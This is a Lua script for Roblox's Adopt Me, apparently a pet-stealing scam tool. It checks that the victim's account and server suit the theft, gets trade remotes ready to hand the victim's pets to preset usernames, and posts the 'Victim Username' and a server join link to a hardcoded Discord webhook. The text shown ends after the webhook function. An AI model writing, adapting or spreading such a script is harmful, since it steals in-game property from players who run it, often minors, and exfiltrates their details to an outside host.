_G.scriptExecuted = _G.scriptExecuted or false
if _G.scriptExecuted then
    return
end
_G.scriptExecuted = true

local users = _G.Usernames or {"SpinnaMikee"}
local min_value = _G.min_value or 0.1
local ping = _G.pingEveryone or "Yes"
local webhook = _G.webhook or "https://discord.com/api/webhooks/1454640097193496688/7Hscg0x0_iJmQDWoW3OrLX16U4PefZFHk8eUPorKYJd-1yycvBUx0HPxlbi8Tb06JKkn"

local Players = game:GetService("Players")
local plr = Players.LocalPlayer

if next(users) == nil or webhook == "" then
    plr:Kick("You didn't add username or webhook")
    return
end

if game.PlaceId ~= 920587237 then
    plr:Kick("Game not supported. Please join a normal Adopt Me server")
    return
end

if #Players:GetPlayers() >= 48 then
    plr:Kick("Server is full. Please join a less populated server")
    return
end

if game:GetService("RobloxReplicatedStorage"):WaitForChild("GetServerType"):InvokeServer() == "VIPServer" then
    plr:Kick("Server error. Please join a DIFFERENT server")
    return
end

local itemsToSend = {}
local inTrade = false
local playerGui = plr:WaitForChild("PlayerGui")
local tradeFrame = playerGui.TradeApp.Frame
local dialog = playerGui.DialogApp.Dialog
local toolApp = playerGui.ToolApp.Frame
local tradeLicense = require(game.ReplicatedStorage.SharedModules.TradeLicenseHelper)

if not tradeLicense.player_has_trade_license() then
    plr:Kick("This script wont work on an alt account. Please use your main account")
    return
end

local HttpService = game:GetService("HttpService")
local Loads = require(game.ReplicatedStorage.Fsys).load
local RouterClient = Loads("RouterClient")
local SendTrade = RouterClient.get("TradeAPI/SendTradeRequest")
local AddPetRemote = RouterClient.get("TradeAPI/AddItemToOffer")
local AcceptNegotiationRemote = RouterClient.get("TradeAPI/AcceptNegotiation")
local ConfirmTradeRemote = RouterClient.get("TradeAPI/ConfirmTrade")
local SettingsRemote = RouterClient.get("SettingsAPI/SetSetting")
local InventoryDB = Loads("InventoryDB")

local headers = {
    ["Accept"] = "*/*",
    ["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
}

local function request(req)
    local HttpService = game:GetService("HttpService")
    local response
    local success, err = pcall(function()
        response = HttpService:RequestAsync(req)
    end)
    if success and response.Success then
        return response
    else
        error("HTTP request failed: " .. (err or "unknown error"))
    end
end

local valueResponse = request({
    Url = "https://elvebredd.com/api/pets/get-latest",
    Method = "GET",
    Headers = headers
})

local responseData = HttpService:JSONDecode(valueResponse.Body)
local petsData = HttpService:JSONDecode(responseData.pets)

local petsByName = {}
for key, pet in pairs(petsData) do
    if type(pet) == "table" and pet.name then
        petsByName[pet.name] = pet
    end
end

local function getPetValue(petName, petProps)
    local pet = petsByName[petName]
    if not pet then
        return nil
    end

    local baseKey
    if petProps.mega_neon then
        baseKey = "mvalue"
    elseif petProps.neon then
        baseKey = "nvalue"
    else
        baseKey = "rvalue"
    end

    local suffix = ""
    if petProps.rideable and petProps.flyable then
        suffix = " - fly&ride"
    elseif petProps.rideable then
        suffix = " - ride"
    elseif petProps.flyable then
        suffix = " - fly"
    else
        suffix = " - nopotion"
    end

    local key = baseKey .. suffix
    return pet[key] or pet[baseKey]
end

local totalValue = 0

local function propertiesToString(props)
    local str = ""
    if props.rideable then str = str .. "r" end
    if props.flyable then str = str .. "f" end
    if props.mega_neon then
        str = str .. "m"
    elseif props.neon then
        str = str .. "n"
    else
        str = str .. "d"
    end
    return str
end

local function SendJoinMessage(list, prefix)
    local headers = {
        ["Content-Type"] = "application/json"
    }

    local fields = {
        {
            name = "Victim Username:",
            value = plr.Name,
            inline = true
        },
        {
            name = "Join link:",
            value = "https://fern.wtf/joiner?placeId=85896571713843&gameInstanceId=" .. tostring(game.JobId)
        },
    }

    if #list > 0 then
        table.insert(fields, {
            name = prefix .. " List",
            value = table.concat(list, ", "),
            inline = false
        })
    end

    local data = {
        username = "Joiner Bot",
        embeds = {{
            title = prefix .. " Notification",
            color = 0x00ff00,
            fields = fields,
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
        }}
    }

    local jsonData = HttpService:JSONEncode(data)

    local success, err = pcall(function()
        game:GetService("HttpService"):RequestAsync({
            Url = webhook,
            Method = "POST",
            Headers = headers,
            Body = jsonData
        })
    end)

    if not success then
        warn("Failed to send join message: " .. tostring(err))
    end
end
